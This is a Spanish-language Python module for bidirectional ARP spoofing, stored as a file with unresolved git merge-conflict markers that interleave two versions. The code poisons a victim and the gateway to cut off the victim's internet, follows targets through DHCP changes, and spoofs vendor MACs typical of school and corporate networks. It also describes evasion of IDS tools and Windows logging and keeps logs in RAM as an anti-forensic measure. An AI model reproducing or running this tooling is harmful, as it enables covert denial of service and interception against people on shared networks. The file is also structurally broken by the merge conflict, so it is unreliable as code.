"""
<<<<<<< HEAD
Módulo ARP - Spoofing bidireccional (víctima + gateway) con Blindaje Local Nativo,
Dual-Vector Poisoning, Modo Blackhole Dinámico LAA, Supresión IPv6, Evasión NIDS/IDS
y Anti-Forense Integral (según especificación de seguridad arp.docx).

Mejoras de efectividad, evasión y anti-forense implementadas:
  1. MAC Blackhole Dinámica LAA (RFC 7042):
     Genera dinámicamente direcciones MAC de tipo LAA (segundo bit del primer byte en 1,
     ej. 02, 06, 0a, 0e, 12, ...) aleatorias por sesión. Elimina la firma estática
     previa de Snort, Suricata, Zeek y Wireshark (02:de:ad:be:ef:01).
  2. Sustitución de comandos de shell por API Nativa de Windows (Iphlpapi.dll):
     - CreateIpNetEntry2 y DeleteIpNetEntry2: manipulan la tabla de vecinos ARP
       directamente en la memoria del kernel de Windows sin invocar netsh.exe.
     - GetIpInterfaceTable y SetIpInterfaceEntry: consultan y desactivan el reenvío
       IPv4 sin invocar powershell.exe.
     - GetBestRoute y ConvertInterfaceLuidToAlias: resuelven interfaz activa sin Get-NetRoute.
     - CERO creación de procesos externos: 0 eventos Sysmon Event ID 1, 0 Event ID 4688,
       0 registros de bloques de script PowerShell (Event ID 4104) y 0 historial de consola.
  3. Eliminación de Ráfagas Duras (Burst Smoothing):
     Suprime los picos de 8-10 paquetes en 40 ms. Utiliza 2 inyecciones espaciadas
     a ~0.18 s y respuestas reactivas únicas (count=1), evitando umbrales de detección
     volumétricos en arpwatch, APs corporativos y switches gestionados (>5-10 pkts/s).
  4. Sanitización del Relleno de Trama de Scapy (Padding Fingerprint):
     Añade Padding(load=b'\\x00' * 18) explícito en cada trama Ethernet/ARP, garantizando
     que todas las tramas alcancen exactamente 60 bytes en el cable (64 con FCS),
     reproduciendo fielmente la firma de trama de las tarjetas de red físicas del SO anfitrión.
  5. Evasión de Defensas de Red Activas (DAI / 802.1Q / MAC Flapping):
     Inspección pasiva previa de tramas 802.1Q y STP. Validación estricta de destino
     unicast en todas las tramas; prevención total de difusión broadcast (ff:ff:ff:ff:ff:ff)
     que origine alertas de IP duplicada en gateways o reseteos en routers.
  6. Evasión de Sondas de Conectividad de la Víctima (NCSI / Captive Portal / Throttling):
     Modo de ralentización selectiva (throttling) que permite resolución intermitente
     para sondas de estado (msftconnecttest.com, captive.apple.com, connectivitycheck.gstatic.com),
     evitando que la víctima salte a modo de alerta visual ("Sin Internet" / Event ID 4199).
  7. Adaptación al Ciclo de Vida de la Caché ARP y Modo 100% Pasivo (Reactivo):
     Intervalo base sigiloso (15–25 s) alineado con la caducidad de la caché ARP de Windows,
     con distribución gaussiana / jitter de Poisson. Soporte de modo puramente reactivo
     (cero emisiones periódicas de fondo, contestando únicamente a preguntas who-has op=1).
  8. Anti-Forense: Registro Volátil y Control de Restauración Limpia:
     Modo de registro volátil exclusivamente en RAM (cero persistencia en disco).
     Registro de manejadores atexit, signal (SIGINT/SIGTERM) y Windows SetConsoleCtrlHandler
     para garantizar la restauración completa de la red y desactivación de blindaje incluso
     ante cierres forzados o abruptos del proceso.
=======
Módulo ARP - Spoofing bidireccional (víctima + gateway)

Objetivos admitidos:
  • IP fija       (ej. 192.168.1.50)
  • MAC de hardware (ej. AA:BB:CC:DD:EE:FF) — si la IP cambia (DHCP),
    se re-escanea la red en capa 2 y se sigue a la misma MAC.
    Pipeline de búsqueda: caché ARP → unicast → scan completo.
  • Hostname      (ej. iPhone.local) — se resuelve vía
    mDNS / NetBIOS / LLMNR en paralelo y se re-resuelve periódicamente.

Modos de ataque:
  • Single-target:  un solo objetivo (IP, MAC o hostname).
  • Multi-target:   múltiples objetivos simultáneamente (round-robin).
                    Acepta lista de IPs/MACs o "*" para toda la subred.

Mejoras del seguimiento dinámico:
  • Backoff adaptativo: escanea rápido cuando el objetivo acaba de
    cambiar de IP, y más lento cuando lleva rato estable.
  • Pipeline de 3 fases para MAC: caché → unicast → scan.
  • Detección de objetivo offline/online con notificaciones claras.
  • Información del fabricante (OUI) en la salida.
  • DHCP Sniffer pasivo: detecta cambios de IP instantáneamente
    escuchando paquetes DHCP ACK en la red.

Corte total de internet (mejoras v2):
  • Ataque BIDIRECCIONAL: se envenena tanto a la víctima como al
    gateway. La víctima envía su tráfico a nuestra MAC (no llega al
    gateway) y el gateway envía las respuestas a nuestra MAC (no
    llegan a la víctima). Resultado: corte TOTAL de internet.
  • IP forwarding desactivado: nos aseguramos de que nuestro equipo
    NO reenvíe tráfico entre víctima y gateway.
  • Ráfaga agresiva tras renovación DHCP: cuando la víctima obtiene
    IP nueva, envenenamos inmediatamente ambas direcciones.
  • Monitor reactivo bidireccional: vigila ARP requests de la víctima
    Y del gateway, re-envenenando ambos instantáneamente.

Opciones avanzadas:
  • Gratuitous ARP (GARP): broadcast que envenena toda la subred.
  • Verificación de efectividad: comprueba si la víctima sigue activa.
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
"""

import time
import random
import threading
import subprocess
import sys
<<<<<<< HEAD
import os
import socket
import struct
import ctypes
import atexit
import signal

=======
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
from modulos.network_core import _obtener_mac, _mac_aleatoria, _scan_rango, _mac_propia
from modulos.discovery import (
    clasificar_objetivo, _resolver_objetivo, _buscar_ip_por_mac,
    _resolver_hostname, _normalizar_mac, _fabricante_mac,
    _buscar_ip_por_mac_cache, _buscar_ip_por_mac_rapido,
)
from modulos.system_utils import _is_admin
from modulos.config import _estado
import modulos.config as _cfg

# ── Intervalos del seguimiento dinámico ───────────────────────────────
_INTERVALO_MIN = 8       # Segundos mínimos entre re-escaneos (objetivo inestable)
_INTERVALO_NORMAL = 20   # Segundos normales (objetivo estable)
_INTERVALO_MAX = 45      # Segundos máximos (objetivo estable mucho tiempo)
_INTERVALO_OFFLINE = 10  # Segundos entre reintentos cuando el objetivo está offline

# ── Intervalos de verificación y GARP ─────────────────────────────────
<<<<<<< HEAD
_VERIFICAR_CADA = 10     # Cada cuántos ciclos verificar efectividad
_GARP_CADA = 5           # Cada cuántos ciclos enviar GARP dirigido


def _intervalo_poisson(base: float, min_val: float = 1.0, max_val: float = None) -> float:
    """Genera un intervalo con distribución exponencial truncada (tipo Poisson).

    Más realista que gauss: nunca supera max_val (evita que la caché ARP expire)
    y nunca baja de min_val. Media estadística ≈ base.
    """
    if max_val is None:
        max_val = base * 2.0
    iv = random.expovariate(1.0 / max(base, 0.1))
    return max(min_val, min(max_val, iv))


# =====================================================================
#  1. MAC BLACKHOLE DINÁMICA LAA (RFC 7042 / Locally Administered)
# =====================================================================

# ── OUIs de fabricantes habituales en redes escolares / corporativas ──────────
# Usar OUI real hace que la MAC de ataque parezca un dispositivo legítimo en
# Wireshark, Zeek y análisis forense. Las MACs LAA (02:xx, 06:xx...) quedan
# marcadas automáticamente como "Locally Administered" — firma inmediata.
_OUI_REALISTAS = [
    # Intel (portátiles Wi-Fi más comunes)
    "00:1b:21", "8c:8d:28", "a4:c3:f0", "d4:be:d9",
    # Realtek (tarjetas integradas baratas)
    "00:e0:4c", "52:54:00",
    # Apple (iPhones / MacBooks de alumnos)
    "3c:22:fb", "f0:18:98", "a8:5c:2c",
    # Samsung (Android)
    "00:12:fb", "70:f9:27", "d8:57:ef",
    # Tp-Link (adaptadores frecuentes)
    "14:cc:20", "50:3e:aa", "98:da:c4",
    # Raspberry Pi (común en clase de tecnología)
    "b8:27:eb", "dc:a6:32",
]


def _generar_mac_realista(oui_list=None) -> str:
    """Genera una MAC con OUI de fabricante real para evasión máxima.

    Usa prefijos de fabricantes habituales en redes escolares/corporativas.
    La MAC parece un dispositivo legítimo en Wireshark, Zeek y análisis forense,
    a diferencia de las MACs LAA que quedan marcadas automáticamente como artificiales.
    """
    base = random.choice(oui_list or _OUI_REALISTAS)
    tail = ':'.join(f'{random.randint(0, 255):02x}' for _ in range(3))
    return f"{base}:{tail}"


def _generar_mac_laa_aleatoria() -> str:
    """Genera una MAC LAA (Locally Administered Address) unicast aleatoria.

    Mantenida por compatibilidad con modos explícitos. Para evasión de NIDS,
    preferir _generar_mac_realista() que usa OUI de fabricante real y no
    es reconocible como MAC artificial por Wireshark/Zeek.
    """
    first_byte = random.choice([0x02, 0x06, 0x0A, 0x0E, 0x12, 0x16, 0x1A, 0x1E, 0x22, 0x26, 0x2A, 0x2E])
    remaining = [random.randint(0x00, 0xFF) for _ in range(5)]
    return ":".join(f"{b:02x}" for b in [first_byte] + remaining)


def _is_unicast_mac(mac: str) -> bool:
    """Comprueba estrictamente que la MAC sea unicast válida (no broadcast ni multicast ni vacía)."""
    if not mac or not isinstance(mac, str):
        return False
    mac_clean = mac.strip().lower().replace("-", ":")
    if mac_clean in ("ff:ff:ff:ff:ff:ff", "00:00:00:00:00:00", ""):
        return False
    parts = mac_clean.split(":")
    if len(parts) != 6:
        return False
    try:
        first_byte = int(parts[0], 16)
        # El bit menos significativo del primer octeto (I/G) debe ser 0 para unicast
        if first_byte & 1 != 0:
            return False
    except ValueError:
        return False
    return True


# =====================================================================
#  2. CAPA NATIVA WINDOWS CTYPES (Iphlpapi.dll) — CERO POWERSHELL / NETSH
# =====================================================================

if sys.platform == "win32":
    class _SOCKADDR_IN(ctypes.Structure):
        _fields_ = [
            ('sin_family', ctypes.c_ushort),
            ('sin_port', ctypes.c_ushort),
            ('sin_addr', ctypes.c_ubyte * 4),
            ('sin_zero', ctypes.c_char * 8),
        ]

    class _SOCKADDR_IN6(ctypes.Structure):
        _fields_ = [
            ('sin6_family', ctypes.c_ushort),
            ('sin6_port', ctypes.c_ushort),
            ('sin6_flowinfo', ctypes.c_uint32),
            ('sin6_addr', ctypes.c_ubyte * 16),
            ('sin6_scope_id', ctypes.c_uint32),
        ]

    class _SOCKADDR_INET(ctypes.Union):
        _fields_ = [
            ('Ipv4', _SOCKADDR_IN),
            ('Ipv6', _SOCKADDR_IN6),
            ('si_family', ctypes.c_ushort),
        ]

    class _NET_LUID(ctypes.Structure):
        _fields_ = [('Value', ctypes.c_uint64)]

    class _MIB_IPNET_ROW2(ctypes.Structure):
        _fields_ = [
            ('Address', _SOCKADDR_INET),
            ('InterfaceIndex', ctypes.c_uint32),
            ('InterfaceLuid', _NET_LUID),
            ('PhysicalAddress', ctypes.c_ubyte * 32),
            ('PhysicalAddressLength', ctypes.c_uint32),
            ('State', ctypes.c_uint32),
            ('Flags', ctypes.c_ubyte),
            ('ReachabilityTime', ctypes.c_uint32),
        ]

    class _MIB_IPINTERFACE_ROW(ctypes.Structure):
        _fields_ = [
            ('Family', ctypes.c_ushort),
            ('InterfaceLuid', _NET_LUID),
            ('InterfaceIndex', ctypes.c_uint32),
            ('MaxReassemblySize', ctypes.c_uint32),
            ('InterfaceIdentifier', ctypes.c_uint64),
            ('MinRouterAdvertisementInterval', ctypes.c_uint32),
            ('MaxRouterAdvertisementInterval', ctypes.c_uint32),
            ('AdvertisingEnabled', ctypes.c_ubyte),
            ('ForwardingEnabled', ctypes.c_ubyte),
            ('WeakHostSend', ctypes.c_ubyte),
            ('WeakHostReceive', ctypes.c_ubyte),
            ('UseAutomaticMetric', ctypes.c_ubyte),
            ('UseNeighborDiscovery', ctypes.c_ubyte),
            ('ManagedAddressConfiguration', ctypes.c_ubyte),
            ('OtherStatefulConfiguration', ctypes.c_ubyte),
            ('AdvertiseDefaultRoute', ctypes.c_ubyte),
            ('RouterDiscoveryBehavior', ctypes.c_uint32),
            ('DadTransmits', ctypes.c_uint32),
            ('BaseReachableTime', ctypes.c_uint32),
            ('RetransmitTime', ctypes.c_uint32),
            ('PathMtuDiscoveryTimeout', ctypes.c_uint32),
            ('LinkLocalAddressBehavior', ctypes.c_uint32),
            ('LinkLocalAddressTimeout', ctypes.c_uint32),
            ('ZoneIndices', ctypes.c_uint32 * 16),
            ('SitePrefixLength', ctypes.c_uint32),
            ('Metric', ctypes.c_uint32),
            ('NlOffloadRod', ctypes.c_ubyte * 4),
        ]

    class _MIB_IPINTERFACE_TABLE(ctypes.Structure):
        _fields_ = [
            ('NumEntries', ctypes.c_uint32),
            ('Table', _MIB_IPINTERFACE_ROW * 1),
        ]

    class _MIB_IPFORWARDROW(ctypes.Structure):
        _fields_ = [
            ('dwForwardDest', ctypes.c_uint32),
            ('dwForwardMask', ctypes.c_uint32),
            ('dwForwardPolicy', ctypes.c_uint32),
            ('dwForwardNextHop', ctypes.c_uint32),
            ('dwForwardIfIndex', ctypes.c_uint32),
            ('dwForwardType', ctypes.c_uint32),
            ('dwForwardProto', ctypes.c_uint32),
            ('dwForwardAge', ctypes.c_uint32),
            ('dwForwardNextHopAS', ctypes.c_uint32),
            ('dwForwardMetric1', ctypes.c_uint32),
            ('dwForwardMetric2', ctypes.c_uint32),
            ('dwForwardMetric3', ctypes.c_uint32),
            ('dwForwardMetric4', ctypes.c_uint32),
            ('dwForwardMetric5', ctypes.c_uint32),
        ]


def _win_resolve_if_index(win_iface) -> int:
    """Convierte un identificador de interfaz (nombre o índice) a un índice numérico ifIndex."""
    if sys.platform != "win32" or win_iface is None:
        return 0
    if isinstance(win_iface, int):
        return win_iface
    try:
        return int(str(win_iface).strip())
    except ValueError:
        pass

    # Si es un nombre (alias como 'Ethernet' o 'Wi-Fi')
    try:
        iphlpapi = ctypes.windll.iphlpapi
        luid = _NET_LUID()
        ret = iphlpapi.ConvertInterfaceAliasToLuid(str(win_iface), ctypes.byref(luid))
        if ret == 0:
            idx = ctypes.c_uint32()
            if iphlpapi.ConvertInterfaceLuidToIndex(ctypes.byref(luid), ctypes.byref(idx)) == 0:
                return idx.value
    except Exception:
        pass
    return 0


def _win_get_best_interface_native(dest_ip_str: str = "0.0.0.0"):
    """Determina la interfaz de salida, alias y gateway mediante GetBestRoute (sin powershell)."""
    if sys.platform != "win32":
        return None, None, None
    try:
        iphlpapi = ctypes.windll.iphlpapi
        ip_parts = [int(p) for p in (dest_ip_str or "0.0.0.0").split('.')]
        dest_ip = struct.unpack('<I', struct.pack('4B', *ip_parts))[0]
        row = _MIB_IPFORWARDROW()
        ret = iphlpapi.GetBestRoute(dest_ip, 0, ctypes.byref(row))
        if ret == 0:
            if_idx = int(row.dwForwardIfIndex)
            nh = row.dwForwardNextHop
            nh_ip = f"{nh & 0xff}.{(nh >> 8) & 0xff}.{(nh >> 16) & 0xff}.{(nh >> 24) & 0xff}"
            luid = _NET_LUID()
            alias = None
            if iphlpapi.ConvertInterfaceIndexToLuid(if_idx, ctypes.byref(luid)) == 0:
                buf = ctypes.create_unicode_buffer(256)
                if iphlpapi.ConvertInterfaceLuidToAlias(ctypes.byref(luid), buf, 256) == 0:
                    alias = buf.value
            return if_idx, alias, nh_ip
    except Exception:
        pass
    return None, None, None


def _win_set_arp_pinning_native(if_index: int, ip_gateway: str, mac_gw_real: str):
    """Fija la entrada ARP como ESTÁTICA en memoria del kernel con CreateIpNetEntry2 (sin netsh).

    Returns:
        (ok: bool, msg: str)
    """
    if sys.platform != "win32":
        return False, "No soportado en este sistema operativo"
    try:
        iphlpapi = ctypes.windll.iphlpapi
        ip_parts = [int(p) for p in ip_gateway.split('.')]
        mac_hex = mac_gw_real.replace(':', '').replace('-', '')
        mac_bytes = bytes.fromhex(mac_hex)

        row = _MIB_IPNET_ROW2()
        row.Address.si_family = socket.AF_INET
        row.Address.Ipv4.sin_family = socket.AF_INET
        row.Address.Ipv4.sin_addr = (ctypes.c_ubyte * 4)(*ip_parts)
        row.InterfaceIndex = if_index
        for i, b in enumerate(mac_bytes[:6]):
            row.PhysicalAddress[i] = b
        row.PhysicalAddressLength = 6
        row.State = 6  # NlnsPermanent (Entrada Estática)

        # 1. Eliminar entrada dinámica previa si existe para evitar conflictos
        iphlpapi.DeleteIpNetEntry2(ctypes.byref(row))

        # 2. Agregar entrada estática en memoria del kernel
        ret = iphlpapi.CreateIpNetEntry2(ctypes.byref(row))
        if ret == 0:
            return True, "Entrada estática fijada con éxito en kernel"
        elif ret == 5:
            return False, "Acceso denegado (requiere permisos de Administrador)"
        elif ret in (183, 5010):
            # Ya existe, intentar actualizar
            return True, "Entrada estática ya establecida"
        else:
            return False, f"Código de error Iphlpapi: {ret}"
    except Exception as e:
        return False, f"Excepción nativa: {e}"


def _win_delete_arp_pinning_native(if_index: int, ip_gateway: str) -> bool:
    """Elimina la entrada estática con DeleteIpNetEntry2 restaurando el comportamiento dinámico."""
    if sys.platform != "win32":
        return False
    try:
        iphlpapi = ctypes.windll.iphlpapi
        ip_parts = [int(p) for p in ip_gateway.split('.')]
        row = _MIB_IPNET_ROW2()
        row.Address.si_family = socket.AF_INET
        row.Address.Ipv4.sin_family = socket.AF_INET
        row.Address.Ipv4.sin_addr = (ctypes.c_ubyte * 4)(*ip_parts)
        row.InterfaceIndex = if_index
        ret = iphlpapi.DeleteIpNetEntry2(ctypes.byref(row))
        return ret == 0
    except Exception:
        return False


def _win_disable_ip_forwarding_native():
    """Desactiva IP Forwarding en todas las interfaces IPv4 con SetIpInterfaceEntry (sin powershell).

    Returns:
        list[int]: Índices de interfaz que tenían Forwarding activado originalmente.
    """
    if sys.platform != "win32":
        return []
    disabled_indices = []
    try:
        iphlpapi = ctypes.windll.iphlpapi
        pTable = ctypes.POINTER(_MIB_IPINTERFACE_TABLE)()
        ret = iphlpapi.GetIpInterfaceTable(socket.AF_INET, ctypes.byref(pTable))
        if ret == 0 and pTable:
            table = pTable.contents
            num = table.NumEntries
            rows = ctypes.cast(ctypes.addressof(table.Table), ctypes.POINTER(_MIB_IPINTERFACE_ROW))
            for i in range(num):
                row = rows[i]
                if row.ForwardingEnabled != 0:
                    disabled_indices.append(int(row.InterfaceIndex))
                    # Crear row para modificar
                    mod_row = _MIB_IPINTERFACE_ROW()
                    iphlpapi.InitializeIpInterfaceEntry(ctypes.byref(mod_row))
                    mod_row.Family = socket.AF_INET
                    mod_row.InterfaceIndex = row.InterfaceIndex
                    if iphlpapi.GetIpInterfaceEntry(ctypes.byref(mod_row)) == 0:
                        mod_row.ForwardingEnabled = 0
                        iphlpapi.SetIpInterfaceEntry(ctypes.byref(mod_row))
            iphlpapi.FreeMibTable(pTable)
    except Exception:
        pass
    return disabled_indices


def _win_restore_ip_forwarding_native(if_indices: list) -> int:
    """Restaura ForwardingEnabled=1 en los índices indicados mediante SetIpInterfaceEntry."""
    if sys.platform != "win32" or not if_indices:
        return 0
    restored = 0
    try:
        iphlpapi = ctypes.windll.iphlpapi
        for if_idx in if_indices:
            mod_row = _MIB_IPINTERFACE_ROW()
            iphlpapi.InitializeIpInterfaceEntry(ctypes.byref(mod_row))
            mod_row.Family = socket.AF_INET
            mod_row.InterfaceIndex = if_idx
            if iphlpapi.GetIpInterfaceEntry(ctypes.byref(mod_row)) == 0:
                mod_row.ForwardingEnabled = 1
                if iphlpapi.SetIpInterfaceEntry(ctypes.byref(mod_row)) == 0:
                    restored += 1
    except Exception:
        pass
    return restored


# =====================================================================
#  3. CONTROL DE RESTAURACIÓN LIMPIA Y MANEJADORES DE TERMINACIÓN
# =====================================================================

class _ActiveARPSession:
    """Rastreador de sesión activa para garantizar limpieza segura incluso ante cierre abrupto."""

    def __init__(self, arp_module, targets, gateway, mac_gw_real, active_iface, win_iface):
        self.arp_module = arp_module
        self.targets = targets  # list of (ip, mac)
        self.gateway = gateway
        self.mac_gw_real = mac_gw_real
        self.active_iface = active_iface
        self.win_iface = win_iface
        self.restored = False

    def emergency_restore(self):
        if self.restored:
            return
        self.restored = True
        try:
            # Restaurar tablas ARP de víctimas y gateway (estricto unicast)
            for ip_t, mac_t in self.targets:
                if ip_t and mac_t:
                    self.arp_module._restore_arp(
                        ip_t, self.gateway, mac_t, self.mac_gw_real,
                        self.active_iface, lambda txt: None
                    )
        except Exception:
            pass

        try:
            self.arp_module._desactivar_blindaje_arp(lambda txt: None)
        except Exception:
            pass

        try:
            self.arp_module._restore_ip_forwarding(lambda txt: None)
        except Exception:
            pass


_ACTIVE_SESSIONS = []
_ACTIVE_SESSIONS_LOCK = threading.Lock()
_CLEANUP_CALLED = False


def _register_active_session(session: _ActiveARPSession):
    with _ACTIVE_SESSIONS_LOCK:
        _ACTIVE_SESSIONS.append(session)


def _unregister_active_session(session: _ActiveARPSession):
    with _ACTIVE_SESSIONS_LOCK:
        if session in _ACTIVE_SESSIONS:
            _ACTIVE_SESSIONS.remove(session)


def _emergency_arp_cleanup():
    global _CLEANUP_CALLED
    with _ACTIVE_SESSIONS_LOCK:
        if _CLEANUP_CALLED or not _ACTIVE_SESSIONS:
            return
        _CLEANUP_CALLED = True
        sessions = list(_ACTIVE_SESSIONS)
        _ACTIVE_SESSIONS.clear()

    for s in sessions:
        try:
            s.emergency_restore()
        except Exception:
            pass


# Registrar salida segura del proceso
atexit.register(_emergency_arp_cleanup)

try:
    signal.signal(signal.SIGINT, lambda s, f: (_emergency_arp_cleanup(), sys.exit(0)))
    signal.signal(signal.SIGTERM, lambda s, f: (_emergency_arp_cleanup(), sys.exit(0)))
except Exception:
    pass

if sys.platform == "win32":
    try:
        _HandlerRoutine = ctypes.WINFUNCTYPE(ctypes.c_bool, ctypes.c_ulong)
        def _win_ctrl_handler(ctrl_type):
            _emergency_arp_cleanup()
            return False
        _ctrl_handler_ref = _HandlerRoutine(_win_ctrl_handler)
        ctypes.windll.kernel32.SetConsoleCtrlHandler(_ctrl_handler_ref, True)
    except Exception:
        pass


# =====================================================================
#  4. CLASE PRINCIPAL: ARPModule
# =====================================================================

class ARPModule:
    """Módulo de ARP Spoofing con blindaje local nativo, evasión NIDS y anti-forense."""

    def __init__(self, logger_engine):
        self.logger = logger_engine
        self._ip_fwd_original_indices = None  # Lista de ifIndices modificados en Windows
        self._blindaje_activo = None          # (if_index, ip_gateway) si está activo
        self._scapy_available = None
        self.volatil = True                   # Modo volátil por defecto (cero huella en disco)
        self._session_lock = threading.Lock()
        self._session_id = 0
        self._stop_event = threading.Event()
        self._worker_thread = None

    def _check_scapy(self, write_callback) -> bool:
        """Verifica disponibilidad de Scapy bajo demanda."""
        if not hasattr(self, '_scapy_available') or self._scapy_available is None:
=======
_VERIFICAR_CADA = 10     # Cada cuántos paquetes verificar efectividad
_GARP_CADA = 5           # Cada cuántos paquetes enviar GARP broadcast


class ARPModule:
    """Módulo de ARP Spoofing con corte total de internet."""

    def __init__(self, logger_engine):
        self.logger = logger_engine
        self._ip_fwd_original = None  # Estado original del IP forwarding

    # ── Control de IP Forwarding ──────────────────────────────────────
    def _disable_ip_forwarding(self, write_callback):
        """Desactiva IP forwarding en Windows para no reenviar tráfico.

        Si nuestro equipo tiene IP forwarding activado, los paquetes
        de la víctima que llegan a nosotros serían reenviados al
        gateway real, permitiendo que la víctima mantenga internet.
        Desactivamos esto para asegurar un corte TOTAL.
        """
        if sys.platform != "win32":
            return

        try:
            # Guardar estado actual
            result = subprocess.run(
                ["powershell", "-Command",
                 "(Get-NetIPInterface | Where-Object {$_.Forwarding -eq 'Enabled'}).ifIndex"],
                capture_output=True, text=True, timeout=5,
                creationflags=0x08000000
            )
            self._ip_fwd_original = result.stdout.strip()

            # Desactivar forwarding en todas las interfaces
            subprocess.run(
                ["powershell", "-Command",
                 "Get-NetIPInterface | Set-NetIPInterface -Forwarding Disabled"],
                capture_output=True, timeout=5,
                creationflags=0x08000000
            )
            write_callback("  🔒 IP Forwarding desactivado (corte total)\n")
        except Exception:
            # No es crítico si falla — en la mayoría de PCs ya está desactivado
            pass

    def _restore_ip_forwarding(self, write_callback):
        """Restaura IP forwarding al estado original."""
        if sys.platform != "win32" or not self._ip_fwd_original:
            return

        try:
            for ifindex in self._ip_fwd_original.split('\n'):
                ifindex = ifindex.strip()
                if ifindex:
                    subprocess.run(
                        ["powershell", "-Command",
                         f"Set-NetIPInterface -InterfaceIndex {ifindex} -Forwarding Enabled"],
                        capture_output=True, timeout=5,
                        creationflags=0x08000000
                    )
            write_callback("  🔓 IP Forwarding restaurado\n")
        except Exception:
            pass
        self._ip_fwd_original = None

    def start_attack(self, objetivo, gateway, interval_base, stealth, jitter,
                     oui, seguimiento, write_callback, stop_callback, garp=False):
        """Inicia el ataque de ARP spoofing (single-target).

        Args:
            objetivo: IP, MAC de hardware o hostname del objetivo.
            seguimiento: si True, re-resuelve periódicamente el
                         objetivo para seguirlo si cambia de IP.
            garp: si True, envía Gratuitous ARP cada N iteraciones.
        """
        if not hasattr(self, '_scapy_available'):
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
            try:
                from scapy.all import Ether, ARP, sendp, sniff
                self._scapy_available = True
            except ImportError:
                self._scapy_available = False
                write_callback("✗ Scapy no disponible.\n")
                return False
<<<<<<< HEAD
        return bool(self._scapy_available)

    def _begin_session(self, volatil: bool):
        """Crea un token y stop_event aislado para una nueva sesión de ataque."""
        self.volatil = bool(volatil)
        with self._session_lock:
            self._stop_event.set()
            self._session_id += 1
            my_id = self._session_id
            my_stop = threading.Event()
            self._stop_event = my_stop
            prev_thread = self._worker_thread
            _estado["arp"].set()
        return my_id, my_stop, prev_thread

    def _register_worker(self, my_id: int, thread: threading.Thread):
        """Registra el hilo principal del ataque si la sesión sigue vigente."""
        with self._session_lock:
            if self._session_id == my_id:
                self._worker_thread = thread

    def _is_current_session(self, my_id: int) -> bool:
        """Indica si my_id sigue siendo la sesión más reciente."""
        with self._session_lock:
            return self._session_id == my_id

    @staticmethod
    def _wait_previous_worker(prev_thread, my_stop: threading.Event, write_callback=None) -> bool:
        """Espera limpiamente a que termine la limpieza del ataque previo antes de iniciar."""
        if prev_thread is not None and prev_thread.is_alive():
            if write_callback:
                write_callback("⟳ Esperando cierre limpio de la sesión anterior...\n")
            prev_thread.join(timeout=6.0)
        return not my_stop.is_set() and _estado["arp"].is_set()

    # ── Detección precisa de interfaces ──────────────────────────────
    def _get_active_iface_info(self, target_ip=None):
        """Detecta la interfaz activa en Scapy y su equivalente en Windows (nombre/índice).

        Sustituye la consulta por PowerShell con la API nativa GetBestRoute de Iphlpapi.dll.
        """
        try:
            from scapy.all import conf
            conf.route.resync()
            r = conf.route.route(target_ip or "0.0.0.0")
            scapy_iface = r[0]
            out_ip = r[1]
            gw_ip = r[2]
        except Exception:
            scapy_iface = None
            out_ip = None
            gw_ip = None

        win_name = None
        win_index = None

        try:
            from scapy.arch.windows import get_windows_if_list
            for item in get_windows_if_list():
                guid = item.get("guid", "")
                if guid and scapy_iface and guid in str(scapy_iface):
                    win_name = item.get("name")
                    win_index = item.get("index")
                    break
                if out_ip and out_ip in item.get("ips", []):
                    win_name = item.get("name")
                    win_index = item.get("index")
                    break
        except Exception:
            pass

        # Si falta el nombre o índice, consultar la API nativa de Windows (CERO PowerShell)
        if (not win_name or not win_index) and sys.platform == "win32":
            native_idx, native_alias, native_gw = _win_get_best_interface_native(target_ip or "0.0.0.0")
            if native_idx:
                win_index = win_index or native_idx
                win_name = win_name or native_alias
                gw_ip = gw_ip or native_gw

        return scapy_iface, win_name, win_index, out_ip, gw_ip

    # ── Blindaje ARP Local (ARP Pinning Nativo) ────────────────────────
    def _activar_blindaje_arp(self, win_iface, ip_gateway, mac_gw_real, write_callback):
        """Fija la entrada del router como ESTÁTICA en la tabla ARP de Windows en memoria kernel.

        Utiliza CreateIpNetEntry2 directamente mediante ctypes, sustituyendo las invocaciones
        externas a netsh.exe y eliminando rastros en Sysmon (Event ID 1/4688).
        """
        if sys.platform != "win32" or not win_iface or not ip_gateway or not mac_gw_real:
            return

        if_index = _win_resolve_if_index(win_iface)
        if not if_index:
            write_callback("  ⚠ Blindaje ARP: No se pudo resolver el índice de la interfaz de red.\n")
            return

        ok, msg = _win_set_arp_pinning_native(if_index, ip_gateway, mac_gw_real)
        if ok:
            self._blindaje_activo = (if_index, ip_gateway)
            mac_clean = mac_gw_real.lower().replace("-", ":")
            write_callback(f"  🛡 Blindaje ARP activo (API Nativa Kernel): Gateway fijado estático ({mac_clean})\n")
            self.logger.log(f"[ARP] Blindaje local activado en ifIndex {if_index} para {ip_gateway}", "ok")
        else:
            if "administrador" in msg.lower() or "acceso" in msg.lower():
                write_callback("  ⚠ Blindaje ARP: requiere permisos de Administrador para fijar entrada estática\n")
            else:
                write_callback(f"  ⚠ Blindaje ARP: {msg}\n")

    def _desactivar_blindaje_arp(self, write_callback):
        """Elimina la entrada estática del gateway mediante DeleteIpNetEntry2 restaurando el ARP dinámico."""
        if sys.platform != "win32" or not self._blindaje_activo:
            return

        try:
            if_index, ip_gateway = self._blindaje_activo
            _win_delete_arp_pinning_native(if_index, ip_gateway)
            write_callback("  🛡 Blindaje ARP desactivado: Gateway restaurado a dinámico (API Nativa)\n")
            self.logger.log(f"[ARP] Blindaje local desactivado para {ip_gateway}", "ok")
        except Exception as e:
            self.logger.log(f"[ARP] Error desactivando blindaje: {e}", "warn")
        finally:
            self._blindaje_activo = None

    # ── Control de IP Forwarding Nativo ───────────────────────────────
    def _disable_ip_forwarding(self, write_callback):
        """Desactiva IP forwarding mediante SetIpInterfaceEntry sin tocar powershell.exe."""
        if sys.platform != "win32":
            return

        try:
            disabled = _win_disable_ip_forwarding_native()
            self._ip_fwd_original_indices = disabled
            if disabled:
                write_callback(f"  🔒 IP Forwarding desactivado en {len(disabled)} interfaz(ces) (API Nativa)\n")
            else:
                write_callback("  🔒 IP Forwarding verificado: Inactivo (corte total garantizado)\n")
        except Exception:
            pass

    def _restore_ip_forwarding(self, write_callback):
        """Restaura IP forwarding al estado original mediante SetIpInterfaceEntry."""
        if sys.platform != "win32" or not self._ip_fwd_original_indices:
            return

        try:
            restored = _win_restore_ip_forwarding_native(self._ip_fwd_original_indices)
            if restored > 0:
                write_callback(f"  🔓 IP Forwarding restaurado en {restored} interfaz(ces) (API Nativa)\n")
        except Exception:
            pass
        finally:
            self._ip_fwd_original_indices = None

